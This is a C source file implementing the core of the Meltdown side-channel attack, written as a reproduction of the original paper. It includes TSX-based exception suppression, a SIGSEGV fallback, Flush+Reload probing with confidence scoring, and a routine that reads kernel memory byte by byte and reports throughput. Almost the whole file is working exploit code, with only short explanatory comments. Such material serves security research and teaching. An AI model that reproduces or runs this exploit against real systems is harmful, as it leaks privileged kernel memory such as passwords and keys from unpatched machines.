/*
 * meltdown.c — Meltdown Attack Core (v1)
 *
 * CK: the big addition in v1 vs v0 is TSX exception suppression. let me
 * explain why this matters so much for performance.
 *
 * in v0, every single byte read goes through:
 *   flush_probe_array → sigsetjmp → [transient asm] → SIGSEGV →
 *   kernel trap → signal delivery → sigsegv_handler → siglongjmp
 *
 * the SIGSEGV delivery involves a full kernel context switch: saving user
 * registers, delivering the signal, returning via sigreturn. this costs
 * thousands of cycles per byte. on typical hardware, this limits us to
 * maybe 10-50 KB/s.
 *
 * with TSX, every byte read goes through:
 *   flush_probe_array → xbegin → [transient asm] → tx abort (hardware) → done
 *
 * the transaction abort is handled entirely in the CPU — the OS never sees it.
 * cost: ~30-100 cycles per byte instead of thousands. this is why the paper
 * reports 503 KB/s with TSX vs much lower rates with exception handling.
 *
 * the mode selection (MODE_AUTO / MODE_TSX / MODE_SIGNAL) allows falling back
 * to v0-style operation on CPUs without TSX or when TSX is disabled by microcode.
 *
 * paper reference: Section 5.2 (Optimizations), Table 1 (Performance results)
 */

#include "meltdown.h"
#include "flush_reload.h"
#include "tsx.h"

#include <signal.h>
#include <setjmp.h>
#include <stdint.h>
#include <stddef.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <inttypes.h>
#include <time.h>
#include <sys/mman.h>
#include <unistd.h>

/* longjmp buffer for SIGSEGV path */
static sigjmp_buf jump_buffer;

/*
 * SIGSEGV handler — same as v0, unchanged.
 * only active in MODE_SIGNAL. in MODE_TSX we don't get SIGSEGV at all.
 */
static void sigsegv_handler(int sig, siginfo_t *info, void *context)
{
    (void)sig; (void)info; (void)context;
    siglongjmp(jump_buffer, 1);
}

static int install_signal_handler(void)
{
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = sigsegv_handler;
    sa.sa_flags     = SA_SIGINFO;
    sigemptyset(&sa.sa_mask);
    return (sigaction(SIGSEGV, &sa, NULL) == 0) ? 1 : 0;
}

/*
 * allocate probe array and set up signal handler
 *
 * CK: we install the signal handler unconditionally even in TSX mode.
 * TSX transactions can fail for reasons other than the illegal access
 * (e.g., cache pressure evicts a monitored line, or the CPU decides to
 * not start a transaction). in those edge cases, falling back to SIGNAL
 * mode needs the handler to already be installed.
 */
uint8_t *meltdown_init(void)
{
    uint8_t *probe_array;
    int i;

    probe_array = (uint8_t *)mmap(NULL, PROBE_SIZE,
                                   PROT_READ | PROT_WRITE,
                                   MAP_PRIVATE | MAP_ANONYMOUS,
                                   -1, 0);
    if (probe_array == MAP_FAILED) {
        perror("mmap");
        return NULL;
    }

    /* fault in all probe pages */
    for (i = 0; i < PROBE_ENTRIES; i++) {
        probe_array[i * PROBE_PAGE_SIZE] = 1;
    }

    if (!install_signal_handler()) {
        munmap(probe_array, PROBE_SIZE);
        return NULL;
    }

    return probe_array;
}

void meltdown_cleanup(uint8_t *probe_array)
{
    if (probe_array) {
        munmap(probe_array, PROBE_SIZE);
    }
}

/* -------------------------------------------------------------------------
 * resolve MODE_AUTO to actual mode
 * ------------------------------------------------------------------------- */

static meltdown_mode_t resolve_mode(meltdown_mode_t requested)
{
    if (requested == MODE_AUTO) {
        return tsx_available() ? MODE_TSX : MODE_SIGNAL;
    }
    return requested;
}

/* -------------------------------------------------------------------------
 * core read: one byte, TSX path
 *
 * CK: TSX path has NO sigsetjmp. the XBEGIN/XEND wrapper handles the
 * exception entirely in hardware. we just call the transient function,
 * then immediately scan the probe array. clean and fast.
 * ------------------------------------------------------------------------- */

static int read_byte_tsx(uint64_t target_addr, uint8_t *probe_array, int threshold)
{
    int scores[PROBE_ENTRIES];
    int i, best_idx, best_score;

    memset(scores, 0, sizeof(scores));

    for (i = 0; i < MAX_RETRIES; i++) {
        /* clean state */
        flush_probe_array((volatile uint8_t *)probe_array);

        /*
         * execute the transient sequence wrapped in TSX.
         * tsx.h: meltdown_transient_tsx() = _xbegin + asm + _xend.
         * the illegal kernel load causes a transaction abort.
         * cache state (probe array page) persists through the abort.
         */
        meltdown_transient_tsx(target_addr, (volatile uint8_t *)probe_array);

        /* scan — find which probe page got cached */
        {
            int result = scan_probe_array_thresh(
                (volatile uint8_t *)probe_array, threshold);

            if (result > 0) {
                scores[result]++;
                if (scores[result] >= CONFIDENCE_THRESHOLD) {
                    return result;
                }
            }
        }
    }

    best_idx = -1; best_score = 0;
    for (i = 1; i < PROBE_ENTRIES; i++) {
        if (scores[i] > best_score) {
            best_score = scores[i];
            best_idx   = i;
        }
    }
    return (best_score > 0) ? best_idx : -1;
}

/* -------------------------------------------------------------------------
 * core read: one byte, SIGNAL path (v0 approach)
 * ------------------------------------------------------------------------- */

static int read_byte_signal(uint64_t target_addr, uint8_t *probe_array, int threshold)
{
    int scores[PROBE_ENTRIES];
    int i, best_idx, best_score;

    memset(scores, 0, sizeof(scores));

    for (i = 0; i < MAX_RETRIES; i++) {
        flush_probe_array((volatile uint8_t *)probe_array);

        if (sigsetjmp(jump_buffer, 1) == 0) {
            meltdown_transient_signal(target_addr, (volatile uint8_t *)probe_array);
        }
        /* SIGSEGV → siglongjmp → land here */

        {
            int result = scan_probe_array_thresh(
                (volatile uint8_t *)probe_array, threshold);

            if (result > 0) {
                scores[result]++;
                if (scores[result] >= CONFIDENCE_THRESHOLD) {
                    return result;
                }
            }
        }
    }

    best_idx = -1; best_score = 0;
    for (i = 1; i < PROBE_ENTRIES; i++) {
        if (scores[i] > best_score) {
            best_score = scores[i];
            best_idx   = i;
        }
    }
    return (best_score > 0) ? best_idx : -1;
}

/* -------------------------------------------------------------------------
 * public API
 * ------------------------------------------------------------------------- */

int meltdown_read_byte(uint64_t         target_addr,
                        uint8_t         *probe_array,
                        meltdown_mode_t  mode,
                        int              threshold)
{
    meltdown_mode_t actual = resolve_mode(mode);

    if (actual == MODE_TSX) {
        return read_byte_tsx(target_addr, probe_array, threshold);
    } else {
        return read_byte_signal(target_addr, probe_array, threshold);
    }
}

/*
 * read a buffer and collect performance stats
 *
 * CK: the stats struct lets us measure what the paper measured — KB/s and
 * error rate. call meltdown_print_stats() after to see a formatted report.
 */
size_t meltdown_read_buffer(uint64_t          target_addr,
                             uint8_t          *output,
                             size_t            len,
                             uint8_t          *probe_array,
                             meltdown_mode_t   mode,
                             int               threshold,
                             meltdown_stats_t *stats_out)
{
    size_t i;
    size_t successful = 0;
    struct timespec t_start, t_end;
    meltdown_mode_t actual = resolve_mode(mode);

    clock_gettime(CLOCK_MONOTONIC, &t_start);

    for (i = 0; i < len; i++) {
        int val = meltdown_read_byte(target_addr + i, probe_array, mode, threshold);

        if (val >= 0) {
            output[i] = (uint8_t)val;
            successful++;
        } else {
            output[i] = 0xFF;
        }

        /* progress every 16 bytes */
        if (len > 32 && (i % 16) == 0) {
            fprintf(stderr, "\r  [reading] 0x%016" PRIx64 "  %zu/%zu bytes  ",
                    target_addr + i, i, len);
            fflush(stderr);
        }
    }

    if (len > 32) {
        fprintf(stderr, "\r  [reading] done                                   \n");
    }

    clock_gettime(CLOCK_MONOTONIC, &t_end);

    if (stats_out) {
        double elapsed = (double)(t_end.tv_sec  - t_start.tv_sec)
                       + (double)(t_end.tv_nsec - t_start.tv_nsec) / 1e9;
        stats_out->bytes_attempted = len;
        stats_out->bytes_succeeded = successful;
        stats_out->bytes_failed    = len - successful;
        stats_out->elapsed_sec     = elapsed;
        stats_out->kb_per_sec      = (elapsed > 0.0)
                                     ? (double)successful / elapsed / 1024.0
                                     : 0.0;
        stats_out->error_rate      = (len > 0)
                                     ? (double)(len - successful) / (double)len
                                     : 0.0;
        stats_out->mode_used       = (int)actual;
        stats_out->threshold_used  = threshold;
    }

    return successful;
}

/* print stats summary */
void meltdown_print_stats(const meltdown_stats_t *s)
{
    printf("  ┌─────────────────────────────────────────────┐\n");
    printf("  │ Meltdown Read Statistics                     │\n");
    printf("  ├─────────────────────────────────────────────┤\n");
    printf("  │ mode:        %-31s │\n",
           s->mode_used == (int)MODE_TSX ? "TSX (exception suppression)"
                                         : "SIGNAL (SIGSEGV handler)");
    printf("  │ threshold:   %-5d cycles                    │\n", s->threshold_used);
    printf("  │ bytes read:  %zu / %zu (%.1f%%)                  │\n",
           s->bytes_succeeded, s->bytes_attempted,
           (double)s->bytes_succeeded / (double)s->bytes_attempted * 100.0);
    printf("  │ error rate:  %.2f%%                            │\n",
           s->error_rate * 100.0);
    printf("  │ elapsed:     %.2f seconds                    │\n", s->elapsed_sec);
    printf("  │ throughput:  %.1f KB/s                        │\n", s->kb_per_sec);
    printf("  │              (paper max: 503 KB/s with TSX)  │\n");
    printf("  └─────────────────────────────────────────────┘\n");
}

/*
 * self-test: verify Flush+Reload works with user-space values.
 * threshold is the calibrated value.
 */
int selftest_flush_reload(uint8_t *probe_array, int threshold)
{
    uint8_t test_values[] = {1, 42, 100, 127, 200, 255};
    int num_tests = (int)(sizeof(test_values) / sizeof(test_values[0]));
    int correct = 0;
    int i;

    for (i = 0; i < num_tests; i++) {
        uint8_t secret = test_values[i];

        flush_probe_array((volatile uint8_t *)probe_array);

        /* simulate transient encoding (regular access, not transient) */
        volatile uint8_t dummy = probe_array[(uint64_t)secret * PROBE_PAGE_SIZE];
        (void)dummy;

        int recovered = scan_probe_array_thresh(
            (volatile uint8_t *)probe_array, threshold);

        if (recovered == (int)secret) {
            correct++;
        } else {
            fprintf(stderr, "  [selftest] FAIL: encoded %d, recovered %d\n",
                    (int)secret, recovered);
        }
    }
    return (correct == num_tests) ? 1 : 0;
}
